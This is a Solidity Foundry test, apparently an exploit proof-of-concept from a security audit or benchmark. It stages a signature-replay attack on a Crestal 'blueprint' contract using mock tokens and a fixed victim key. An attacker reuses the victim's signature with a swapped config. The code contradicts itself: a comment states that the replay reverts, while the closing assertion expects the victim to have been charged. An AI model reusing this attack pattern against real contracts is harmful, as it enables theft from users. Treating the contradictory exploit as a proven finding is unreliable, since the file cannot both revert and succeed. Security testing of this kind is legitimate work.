// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_420_L05_r1 is ExhibitHarness {
    uint256 constant VICTIM_PK = 0xA11CE;
    address victim;
    address attacker = address(0xCAFE);
    address worker = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);
    bytes32 projId = keccak256("proj-l05");
    bytes32 reqId;
    string constant URL = "app.crestal.network";
    string constant CONFIG1 = "config-one";
    string constant CONFIG2 = "config-two";
    bytes sig;

    function _setup() private {
        victim = vm.addr(VICTIM_PK);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        vm.prank(victim);
        reqId = blueprint.createAgentWithToken(projId, "proposal", address(0), "url", address(mockToken));

        vm.prank(worker);
        blueprint.submitDeploymentRequest(projId, reqId);

        bytes32 digest = blueprint.getRequestDeploymentDigest(projId, CONFIG1, URL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        sig = abi.encodePacked(r, s, v);

        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projId, reqId, CONFIG1, sig);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        _setup();

        uint256 balBefore = mockToken.balanceOf(victim);

        // Attacker replays victim's signature but swaps in attacker-chosen config.
        // Digest binds updatedBase64Config, so recovered signer != victim and this reverts.
        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projId, reqId, CONFIG2, sig);

        assertEq(mockToken.balanceOf(victim), balBefore - 100e18, "victim charged for attacker config");
    }
}
